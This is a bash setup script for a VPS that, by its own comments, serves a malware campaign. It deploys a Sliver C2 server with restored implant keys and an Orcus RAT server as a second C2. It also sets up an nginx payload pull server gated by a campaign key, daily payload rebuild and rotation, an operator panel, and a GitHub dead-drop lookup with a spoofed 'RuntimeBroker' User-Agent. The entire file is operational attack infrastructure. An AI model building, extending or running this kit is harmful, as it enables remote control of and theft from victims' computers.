#!/usr/bin/env bash
# setup.sh — full VPS bootstrap for the RBH chain.
#
# Run from the extracted kit root as root:
#     sudo ./setup.sh
#
# Installs the toolchain + sysroot, nginx, sliver (with the bundled server
# binary and ~/.sliver state so old implants keep their session keys), builds
# the first artifact set, publishes it, and enables the daily timer.

set -euo pipefail

KIT="$(cd "$(dirname "$0")" && pwd)"
BUILDER="/opt/rbh-builder"
SYSROOT_DIR="/opt/msvc-sysroot"
SYSROOT="$SYSROOT_DIR/windows-msvc-sysroot"
SYSHOST="https://github.com/trcrsired/windows-msvc-sysroot/releases/download/2026-11-06/windows-msvc-sysroot.tar.xz"

# shellcheck disable=SC1090
source "$KIT/config/campaign.conf"

[[ "$(id -u)" == "0" ]] || { echo "[!] run as root"; exit 1; }

echo "[+] packages"
export DEBIAN_FRONTEND=noninteractive
apt-get update -qq
apt-get install -y -qq clang lld llvm python3 nginx curl xz-utils openssl python3-cryptography unzip default-jdk-headless

# The MSVC STL this kit compiles against needs a recent clang; the clang-cl
# wrapper is also missing on some distros (Debian 12) even though clang itself
# supports cl mode via argv[0].
CLANG_VER=$(clang --version | grep -oE '[0-9]+\.[0-9]+\.[0-9]+' | head -1 | cut -d. -f1)
if [[ -z "$CLANG_VER" || "$CLANG_VER" -lt 17 ]]; then
    echo "[!] clang ${CLANG_VER:-?} is too old for the MSVC STL headers this kit uses." >&2
    echo "    Install a current clang from apt.llvm.org, e.g. (Debian bookworm):" >&2
    echo "      wget -qO- https://apt.llvm.org/llvm-snapshot.gpg.key | tee /etc/apt/trusted.gpg.d/apt.llvm.org.asc" >&2
    echo "      echo 'deb http://apt.llvm.org/bookworm/ llvm-toolchain-bookworm-19 main' > /etc/apt/sources.list.d/llvm.list" >&2
    echo "      apt-get update && apt-get install -y clang-19 lld-19 llvm-19" >&2
    echo "      ln -sf /usr/lib/llvm-19/bin/{clang-cl,lld-link,llvm-rc} /usr/local/bin/" >&2
    exit 1
fi
if ! command -v clang-cl >/dev/null; then
    ln -sf "$(readlink -f "$(command -v clang)")" /usr/local/bin/clang-cl
    echo "    linked clang-cl -> $(readlink -f /usr/local/bin/clang-cl)"
fi
if ! command -v llvm-rc >/dev/null; then
    RC_BIN=$(ls /usr/lib/llvm-*/bin/llvm-rc 2>/dev/null | head -1)
    [[ -n "$RC_BIN" ]] && ln -sf "$RC_BIN" /usr/local/bin/llvm-rc
fi

echo "[+] sysroot (MSVC headers + static CRT + Windows SDK libs)"
if [[ ! -d "$SYSROOT" ]]; then
    mkdir -p "$SYSROOT_DIR"
    curl -sL -o "$SYSROOT_DIR/sysroot.tar.xz" "$SYSHOST"
    tar -xJf "$SYSROOT_DIR/sysroot.tar.xz" -C "$SYSROOT_DIR"
fi

echo "[+] toolchain at $BUILDER"
mkdir -p "$BUILDER"
for d in src tools config nginx systemd base sliver panel orcus; do
    [[ -d "$KIT/$d" ]] && mkdir -p "$BUILDER/$d" && cp -a "$KIT/$d/." "$BUILDER/$d/"
done
for f in build.sh setup.sh README.md; do
    [[ -f "$KIT/$f" ]] && cp -a "$KIT/$f" "$BUILDER/"
done
chmod +x "$BUILDER/build.sh" "$BUILDER/tools/"*.sh

echo "[+] sliver"
# One instance owns the ports: any pre-existing daemon dies here, or the
# systemd unit bind-fails and crash-loops forever.
pkill -f 'sliver-server' 2>/dev/null || true
sleep 1
mkdir -p /opt/sliver /root/.sliver
install -m 0755 "$KIT/sliver/sliver-server_linux-amd64" /opt/sliver/sliver-server
if [[ -f "$KIT/sliver/sliver-home.tar.gz" && ! -f /root/.sliver/sliver.db ]]; then
    tar -xzf "$KIT/sliver/sliver-home.tar.gz" -C /root/.sliver
    echo "    restored /root/.sliver state (implant keys preserved)"
fi
install -m 0644 "$KIT/systemd/sliver.service" /etc/systemd/system/
systemctl daemon-reload
systemctl enable --now sliver

# Operator client config - regenerated from the restored state so it pairs
# with the server's keys. The sliver client connects straight to the
# multiplayer listener (31337), so lhost should be the PUBLIC address: take
# it from the GitHub vps.txt the chain already resolves (GITHUB_REPO /
# GITHUB_PAT in campaign.conf), or fall back to this box's own address.
OHOST="$(hostname -I | awk '{print $1}')"
if [[ -n "${GITHUB_REPO:-}" && -n "${GITHUB_PAT:-}" ]]; then
    GHOST="$(curl -fsSL -H "Authorization: Bearer $GITHUB_PAT" \
        -H 'Accept: application/vnd.github.raw' -H 'User-Agent: RuntimeBroker' \
        "https://api.github.com/repos/$GITHUB_REPO/contents/${GITHUB_FILE_VPS:-vps.txt}?ref=main" 2>/dev/null \
        | sed -n 's|^base=http://\([^:/]*\).*|\1|p' | head -1 || true)"
    if [[ -n "$GHOST" ]]; then OHOST="$GHOST"; fi
fi
/opt/sliver/sliver-server operator -l "$OHOST" -n access -P all -s /root/.sliver/configs/
echo "    operator config: /root/.sliver/configs/access_${OHOST}.cfg  (client -> ${OHOST}:31337)"

echo "[+] orcus c2"
# Second C2: the Orcus RAT 1.3.1 server ported to .NET 8. Self-contained
# publish, so the box needs no .NET install. Endpoint and secrets come from
# campaign.conf via config/orcus.env.
# Stop before replacing the config: the server mmaps database.sqlite, and
# swapping the file under a live mapping kills it with SIGBUS.
systemctl stop orcus-c2 2>/dev/null || true
mkdir -p /opt/orcus-c2/server /opt/orcus-c2/config
cp -a "$KIT/orcus/server/." /opt/orcus-c2/server/
cp -a "$KIT/orcus/config/." /opt/orcus-c2/config/
chmod +x /opt/orcus-c2/server/Orcus.Server.CommandLine
sed -i "s|^ORCUS_LISTEN=.*|ORCUS_LISTEN=0.0.0.0:$ORCUS_PORT|" /opt/orcus-c2/config/orcus.env
sed -i "s|^ORCUS_PASS=.*|ORCUS_PASS=$ORCUS_PASS|" /opt/orcus-c2/config/orcus.env
sed -i "s|^ORCUS_CERT_PASS=.*|ORCUS_CERT_PASS=$ORCUS_CERT_PASS|" /opt/orcus-c2/config/orcus.env
install -m 0644 "$KIT/orcus/systemd/orcus-c2.service" /etc/systemd/system/
systemctl daemon-reload
systemctl enable --now orcus-c2
echo "    orcus c2    : port $ORCUS_PORT (Windows admin connects here)"

echo "[+] nginx"
sed -e "s/RBH_CAMPAIGN_KEY_PLACEHOLDER/$KEY/" -e "s/RBH_PORT_PLACEHOLDER/$PORT/" \
    "$KIT/nginx/rbh.conf" > /etc/nginx/sites-available/rbh
ln -sf /etc/nginx/sites-available/rbh /etc/nginx/sites-enabled/rbh
rm -f /etc/nginx/sites-enabled/default
nginx -t
systemctl reload nginx
echo "    panel: http://<this-host>:$PORT/panel"

echo "[+] first build + publish"
mkdir -p /srv/payload "$BUILDER/build"
"$BUILDER/tools/rotate.sh"

echo "[+] operator panel"
apt-get install -y -qq python3-flask
mkdir -p "$BUILDER/logs" "$BUILDER/panel"
# Session secret for the panel's cookies.
if [[ ! -f "$BUILDER/panel/secret.key" ]]; then
    openssl rand -hex 32 > "$BUILDER/panel/secret.key"
    chmod 600 "$BUILDER/panel/secret.key"
fi
# Panel password: generate one if the config ships without.
if ! grep -q '^PANEL_PASSWORD=..' "$BUILDER/config/campaign.conf"; then
    PANEL_PW="$(openssl rand -hex 12)"
    sed -i "s|^PANEL_PASSWORD=.*|PANEL_PASSWORD=$PANEL_PW|" "$BUILDER/config/campaign.conf"
    echo "    panel password: $PANEL_PW   (also in /opt/rbh-builder/config/campaign.conf)"
fi
install -m 0644 "$KIT/systemd/rbh-panel.service" /etc/systemd/system/
systemctl daemon-reload
systemctl enable --now rbh-panel

echo "[+] daily timer"
install -m 0644 "$KIT/systemd/rbh-rotate.service" /etc/systemd/system/
install -m 0644 "$KIT/systemd/rbh-rotate.timer" /etc/systemd/system/
systemctl daemon-reload
systemctl enable --now rbh-rotate.timer

echo
echo "[+] setup complete"
echo "    pull server : http://<this-host>:$PORT  (X-RBH-Key: $KEY)"
echo "    panel       : http://<this-host>:$PORT/panel"
echo "    sliver c2   : port $C2_PORT (point GitHub c2.txt at this host)"
echo "    orcus c2    : port $ORCUS_PORT (Orcus admin: <this-host>:$ORCUS_PORT)"
echo "    manifest    : /srv/payload/manifest.txt"
echo "    rotate      : daily 03:17 UTC via rbh-rotate.timer"
